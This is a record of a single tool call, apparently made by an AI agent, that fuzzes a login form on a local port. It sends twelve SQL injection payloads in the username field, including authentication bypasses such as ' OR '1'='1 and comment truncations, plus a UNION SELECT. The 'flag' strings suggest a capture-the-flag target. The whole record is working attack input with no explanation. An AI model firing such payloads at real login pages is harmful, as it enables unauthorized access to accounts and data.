# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"username":"{{params(u)}}"},"fuzztag":true,"identifier":"sqli_login_probe","max-body-size":400,"max-requests":12,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32825/","variables":{"u":["admin' --","' OR '1'='1","test' --","flag' --","' OR 1=1 --","flag'/**/--/**/","test' UNION SELECT 1 --","flag\" --","admin\" --","test%' --","' OR TRUE --","flag' OR '1'='1"]}}}
```

